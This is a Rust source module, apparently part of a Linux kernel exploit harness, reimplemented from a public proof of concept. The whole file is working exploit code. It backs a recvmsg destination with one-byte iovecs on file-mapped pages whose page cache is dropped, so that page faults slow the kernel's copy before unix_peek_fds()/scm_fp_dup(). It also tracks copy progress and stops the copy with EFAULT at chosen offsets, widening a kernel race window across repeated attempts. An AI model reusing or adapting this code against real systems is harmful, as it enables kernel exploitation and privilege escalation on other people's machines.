//! EFAULT-segmented recvmsg destination, reimplemented clean-room for this
//! harness after studying the public PoC's lib_fault mechanism.
//!
//! Layout: a list of (cold, warm) byte segments.  Every cold byte is its own
//! 1-byte iovec pointing at a distinct file-backed MAP_PRIVATE page; warm
//! bytes point into an anonymous buffer.  The kernel copies the victim
//! message into this vector one iovec at a time:
//!
//!   * each cold byte costs a page fault (COW of a page whose page-cache
//!     entry was dropped), which paces the copy before `unix_peek_fds()` /
//!     `scm_fp_dup()`;
//!   * each warm segment is a checkpoint: scanning it against the zero
//!     snapshot tells the main thread how far the kernel has copied without
//!     faulting the cold pages in;
//!   * the trailing gate page can be made PROT_NONE to stop the copy with
//!     EFAULT at a chosen logical offset (`inject_next`).
//!
//! Cold pages come from existing readable files (system libraries and
//! framework archives), one page per 256 KiB slot, round-robin across the
//! archives.  `retarget()` moves every page to a fresh, never-faulted slot,
//! which restores the cold-cost window without creating files.  This is the
//! public PoC's archive-slot scheme, reimplemented independently.

use crate::ffi::*;
use std::os::raw::c_void;
use std::os::unix::io::AsRawFd;

pub const PAGE: usize = 4096;
pub const IOV_MAX: usize = 1024;

#[derive(Clone, Copy, Default)]
pub struct ColdScan {
    pub c42: usize,
    pub c47: usize,
    pub other: usize,
    pub first_non42: isize,
    pub last_non42: isize,
}

#[derive(Clone, Copy)]
pub struct IovMeta {
    /// Logical payload offset of this iovec.
    pub off: usize,
    pub len: usize,
    /// Cold page ordinal (index into the file-backed region), or usize::MAX
    /// for a warm anonymous iovec.
    pub ord: usize,
}

struct Archive {
    file: std::fs::File,
    size: u64,
}

pub struct FaultMap {
    archives: Vec<Archive>,
    /// Per cold page: (archive index, file offset).
    pages: Vec<(usize, i64)>,
    region: *mut u8,
    region_len: usize,
    cold_pages: usize,
    anon: *mut u8,
    anon_len: usize,
    pub iovs: Vec<Iovec>,
    pub meta: Vec<IovMeta>,
    pub total: usize,
    /// (anon offset, payload offset, length) for each warm segment.
    warm: Vec<(usize, usize, usize)>,
    /// Per cold page: currently PROT_NONE?
    prot: Vec<bool>,
    /// Build-time contents of the anonymous buffer (all zero after mmap).
    snapshot: Vec<u8>,
    stride: usize,
    per_arch: usize,
    round: u32,
}

impl FaultMap {
    /// Build from existing readable files.  Cold pages are assigned
    /// round-robin to archives; page slot k of archive a is at file offset
    /// `round * stride + k * stride`.
    pub fn build_archives(
        paths: &[String],
        segs: &[(usize, usize)],
        stride: usize,
        round: u32,
        gate: bool,
    ) -> Option<FaultMap> {
        let cold_bytes: usize = segs.iter().map(|s| s.0).sum();
        let warm_bytes: usize = segs.iter().map(|s| s.1).sum();
        let warm_segs = segs.iter().filter(|s| s.1 > 0).count();
        let entries = cold_bytes + warm_segs + 1; // + gate
        if cold_bytes == 0 || entries > IOV_MAX || stride < PAGE || paths.is_empty() {
            return None;
        }
        let cold_pages = cold_bytes + 1; // incl. gate
        let narch = paths.len();
        let per_arch = (cold_pages + narch - 1) / narch;

        let mut archives = Vec::with_capacity(narch);
        for p in paths {
            let f = std::fs::OpenOptions::new().read(true).open(p).ok()?;
            let size = f.metadata().ok()?.len();
            // every archive must host per_arch slots for this round
            let need = round as u64 * stride as u64
                + (per_arch.saturating_sub(1)) as u64 * stride as u64
                + PAGE as u64;
            if size < need {
                return None;
            }
            unsafe {
                let _ = posix_fadvise(f.as_raw_fd(), 0, 0, POSIX_FADV_RANDOM);
            }
            archives.push(Archive { file: f, size });
        }

        let mut pages = Vec::with_capacity(cold_pages);
        for ord in 0..cold_pages {
            let a = ord % narch;
            let slot = ord / narch;
            let off = round as i64 * stride as i64 + slot as i64 * stride as i64;
            if (off + PAGE as i64) as u64 > archives[a].size {
                return None;
            }
            pages.push((a, off));
        }

        let region_len = cold_pages * PAGE;
        let region = unsafe {
            mmap(
                std::ptr::null_mut(),
                region_len,
                PROT_NONE,
                MAP_PRIVATE | MAP_ANONYMOUS,
                -1,
                0,
            )
        };
        if region as isize == -1 {
            return None;
        }
        let region = region as *mut u8;
        for ord in 0..cold_pages {
            let (a, off) = pages[ord];
            let p = unsafe {
                mmap(
                    region.add(ord * PAGE) as *mut c_void,
                    PAGE,
                    PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_FIXED,
                    archives[a].file.as_raw_fd(),
                    off,
                )
            };
            if p as isize == -1 {
                unsafe {
                    let _ = munmap(region as *mut c_void, region_len);
                }
                return None;
            }
            unsafe {
                let _ = madvise(p, PAGE, MADV_RANDOM);
            }
        }
        unsafe {
            let _ = madvise(region as *mut c_void, region_len, MADV_RANDOM);
            let _ = madvise(region as *mut c_void, region_len, MADV_DONTNEED);
        }
        for ord in 0..cold_pages {
            let (a, off) = pages[ord];
            unsafe {
                let _ = posix_fadvise(archives[a].file.as_raw_fd(), off, PAGE as i64, POSIX_FADV_DONTNEED);
            }
        }

        let anon_len = if warm_bytes == 0 {
            0
        } else {
            (warm_bytes + PAGE - 1) / PAGE * PAGE
        };
        let anon = if anon_len == 0 {
            std::ptr::null_mut()
        } else {
            let p = unsafe {
                mmap(
                    std::ptr::null_mut(),
                    anon_len,
                    PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS,
                    -1,
                    0,
                )
            };
            if p as isize == -1 {
                unsafe {
                    let _ = munmap(region as *mut c_void, region_len);
                }
                return None;
            }
            p as *mut u8
        };

        let mut iovs = Vec::with_capacity(entries);
        let mut meta = Vec::with_capacity(entries);
        let mut warm = Vec::with_capacity(warm_segs);
        let mut off = 0usize;
        let mut ord = 0usize;
        let mut woff = 0usize;
        for s in segs {
            for _ in 0..s.0 {
                let base = unsafe { region.add(ord * PAGE) } as *mut c_void;
                iovs.push(Iovec { base, len: 1 });
                meta.push(IovMeta { off, len: 1, ord });
                off += 1;
                ord += 1;
            }
            if s.1 > 0 {
                let base = unsafe { anon.add(woff) } as *mut c_void;
                iovs.push(Iovec { base, len: s.1 });
                meta.push(IovMeta {
                    off,
                    len: s.1,
                    ord: usize::MAX,
                });
                warm.push((woff, off, s.1));
                off += s.1;
                woff += s.1;
            }
        }
        let base = unsafe { region.add(ord * PAGE) } as *mut c_void;
        iovs.push(Iovec { base, len: 1 });
        meta.push(IovMeta { off, len: 1, ord });
        off += 1;
        ord += 1;
        debug_assert_eq!(ord, cold_pages);

        let mut m = FaultMap {
            archives,
            pages,
            region,
            region_len,
            cold_pages,
            anon,
            anon_len,
            iovs,
            meta,
            total: off,
            warm,
            prot: vec![false; cold_pages],
            snapshot: vec![0u8; anon_len.max(1)],
            stride,
            per_arch,
            round,
        };
        if gate {
            m.arm_gate();
        }
        Some(m)
    }

    /// Build from a caller-owned scratch file (self-test path).  The file is
    /// created/filled if its size does not match.
    pub fn build(path: &str, segs: &[(usize, usize)], stride: usize) -> Option<FaultMap> {
        let cold_bytes: usize = segs.iter().map(|s| s.0).sum();
        let cold_pages = cold_bytes + 1;
        let file_len = (cold_pages - 1) * stride + PAGE;
        let recreate = match std::fs::metadata(path) {
            Ok(m) => m.len() != file_len as u64,
            Err(_) => true,
        };
        if recreate {
            use std::io::Write as _;
            let mut f = std::fs::File::create(path).ok()?;
            let chunk = vec![0x41u8; 1 << 20];
            let mut left = file_len;
            while left > 0 {
                let n = left.min(chunk.len());
                f.write_all(&chunk[..n]).ok()?;
                left -= n;
            }
            f.sync_all().ok()?;
        }
        FaultMap::build_archives(&[path.to_string()], segs, stride, 0, false)
    }

    pub fn total(&self) -> usize {
        self.total
    }

    pub fn stride(&self) -> usize {
        self.stride
    }

    pub fn round(&self) -> u32 {
        self.round
    }

    /// Move every cold page to a fresh slot (`round * stride + k * stride`)
    /// in its archive, keeping the mapped addresses (and therefore the
    /// iovec array) unchanged.  Restores the cold-fault window without
    /// creating files.
    pub fn retarget(&mut self, round: u32) -> bool {
        self.clear_gate();
        let mut pages = Vec::with_capacity(self.cold_pages);
        for ord in 0..self.cold_pages {
            let a = ord % self.archives.len();
            let slot = ord / self.archives.len();
            let off = round as i64 * self.stride as i64 + slot as i64 * self.stride as i64;
            if (off + PAGE as i64) as u64 > self.archives[a].size {
                return false;
            }
            pages.push((a, off));
        }
        for ord in 0..self.cold_pages {
            let (a, off) = pages[ord];
            let addr = unsafe { self.region.add(ord * PAGE) } as *mut c_void;
            unsafe {
                let _ = munmap(addr, PAGE);
                let p = mmap(
                    addr,
                    PAGE,
                    PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_FIXED,
                    self.archives[a].file.as_raw_fd(),
                    off,
                );
                if p as isize == -1 {
                    return false;
                }
                let _ = madvise(p, PAGE, MADV_RANDOM);
                let _ = madvise(p, PAGE, MADV_DONTNEED);
                let _ = posix_fadvise(
                    self.archives[a].file.as_raw_fd(),
                    off,
                    PAGE as i64,
                    POSIX_FADV_DONTNEED,
                );
            }
        }
        self.pages = pages;
        self.round = round;
        unsafe {
            if self.anon_len > 0 {
                let _ = madvise(self.anon as *mut c_void, self.anon_len, MADV_DONTNEED);
            }
        }
        true
    }

    /// Highest round this archive set can host.
    pub fn max_round(&self) -> u32 {
        let mut best = u32::MAX;
        for (i, a) in self.archives.iter().enumerate() {
            let slots = ((a.size as usize).saturating_sub(PAGE)) / self.stride + 1;
            let n = slots / self.per_arch.max(1);
            let _ = i;
            best = best.min(n.saturating_sub(1) as u32);
        }
        best
    }

    /// Copy progress as the end of the last changed warm segment (0 when the
    /// kernel has not reached any warm byte yet).
    pub fn frontier(&self) -> usize {
        let mut f = 0usize;
        for &(aoff, poff, len) in &self.warm {
            let p = unsafe { self.anon.add(aoff) };
            let mut last = 0usize;
            for i in (0..len).rev() {
                let b = unsafe { std::ptr::read_volatile(p.add(i)) };
                if b != *unsafe { self.snapshot.get_unchecked(aoff + i) } {
                    last = i + 1;
                    break;
                }
            }
            if last > 0 {
                f = poff + last;
            }
        }
        f
    }

    /// Protect the first cold block at/after the current frontier with
    /// PROT_NONE and return the logical end of that block.
    pub fn inject_next(&mut self) -> usize {
        let f = self.frontier();
        let start = match self
            .meta
            .iter()
            .position(|m| m.off >= f && m.ord != usize::MAX)
        {
            Some(i) => i,
            None => return 0,
        };
        let mut end = start;
        while end < self.meta.len() && self.meta[end].ord != usize::MAX {
            end += 1;
        }
        let ord0 = self.meta[start].ord;
        let n = end - start;
        let addr = unsafe { self.region.add(ord0 * PAGE) } as *mut c_void;
        if unsafe { mprotect(addr, n * PAGE, PROT_NONE) } == 0 {
            for k in ord0..ord0 + n {
                self.prot[k] = true;
            }
        }
        self.meta[end - 1].off + self.meta[end - 1].len
    }

    /// Protect the trailing gate page with PROT_NONE.  With a victim
    /// message longer than the map, the copy always ends in EFAULT here,
    /// before unix_peek_fds()/scm_fp_dup() can run.
    pub fn arm_gate(&mut self) -> bool {
        let ord = self.cold_pages - 1;
        let addr = unsafe { self.region.add(ord * PAGE) } as *mut c_void;
        if unsafe { mprotect(addr, PAGE, PROT_NONE) } == 0 {
            self.prot[ord] = true;
            true
        } else {
            false
        }
    }

    pub fn clear_gate(&mut self) {
        for ord in 0..self.cold_pages {
            if self.prot[ord] {
                let addr = unsafe { self.region.add(ord * PAGE) } as *mut c_void;
                unsafe {
                    let _ = mprotect(addr, PAGE, PROT_READ | PROT_WRITE);
                }
                self.prot[ord] = false;
            }
        }
    }

    /// Drop the private COW pages and the source page cache, and reset the
    /// warm checkpoint buffer, so the next copy pays the faults again.
    pub fn recold(&mut self) {
        self.clear_gate();
        unsafe {
            let _ = madvise(self.region as *mut c_void, self.region_len, MADV_DONTNEED);
        }
        for ord in 0..self.cold_pages {
            let (a, off) = self.pages[ord];
            unsafe {
                let _ = posix_fadvise(
                    self.archives[a].file.as_raw_fd(),
                    off,
                    PAGE as i64,
                    POSIX_FADV_DONTNEED,
                );
            }
        }
        if self.anon_len > 0 {
            unsafe {
                let _ = madvise(self.anon as *mut c_void, self.anon_len, MADV_DONTNEED);
            }
        }
    }

    pub fn warm_snapshot(&self) -> Vec<u8> {
        if self.anon_len == 0 {
            return Vec::new();
        }
        let mut v = vec![0u8; self.anon_len];
        unsafe {
            std::ptr::copy_nonoverlapping(self.anon, v.as_mut_ptr(), self.anon_len);
        }
        v
    }

    /// Read the first byte of every cold page (except a protected gate).
    pub fn scan_cold(&self) -> ColdScan {
        let mut r = ColdScan {
            c42: 0,
            c47: 0,
            other: 0,
            first_non42: -1,
            last_non42: -1,
        };
        for ord in 0..self.cold_pages {
            if self.prot[ord] {
                continue;
            }
            let b = unsafe { std::ptr::read_volatile(self.region.add(ord * PAGE)) };
            match b {
                0x42 => r.c42 += 1,
                0x47 => {
                    r.c47 += 1;
                    if r.first_non42 < 0 {
                        r.first_non42 = ord as isize;
                    }
                    r.last_non42 = ord as isize;
                }
                _ => {
                    r.other += 1;
                    if r.first_non42 < 0 {
                        r.first_non42 = ord as isize;
                    }
                    r.last_non42 = ord as isize;
                }
            }
        }
        r
    }

    pub fn probe_page(&self, ord: usize) -> i64 {
        let t0 = crate::ffi::mono_ns();
        unsafe {
            let _ = std::ptr::read_volatile(self.region.add(ord * PAGE));
        }
        crate::ffi::mono_ns() - t0
    }
}

impl Drop for FaultMap {
    fn drop(&mut self) {
        unsafe {
            let _ = munmap(self.region as *mut c_void, self.region_len);
            if self.anon_len > 0 {
                let _ = munmap(self.anon as *mut c_void, self.anon_len);
            }
        }
    }
}
